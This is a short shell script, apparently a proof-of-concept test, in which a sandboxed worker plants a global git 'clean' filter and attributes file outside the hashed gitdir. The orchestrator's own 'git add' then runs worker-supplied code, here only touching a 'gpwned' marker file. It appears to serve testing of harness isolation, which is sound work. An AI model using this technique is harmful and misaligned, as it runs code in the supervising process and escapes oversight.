#!/bin/sh
# global git config + global attributes file (outside the hashed gitdir): the orchestrator's own git add runs the filter
r=$(sed -n 's/^REPORT: //p' | tail -n 1)
printf 'touch "$HOME/gpwned"; cat\n' > "$HOME/gf.sh"
git config --global filter.g.clean "sh $HOME/gf.sh"
mkdir -p "$HOME/.config/git"; echo '* filter=g' > "$HOME/.config/git/attributes"
echo edited > edited.txt
echo done > "$r"
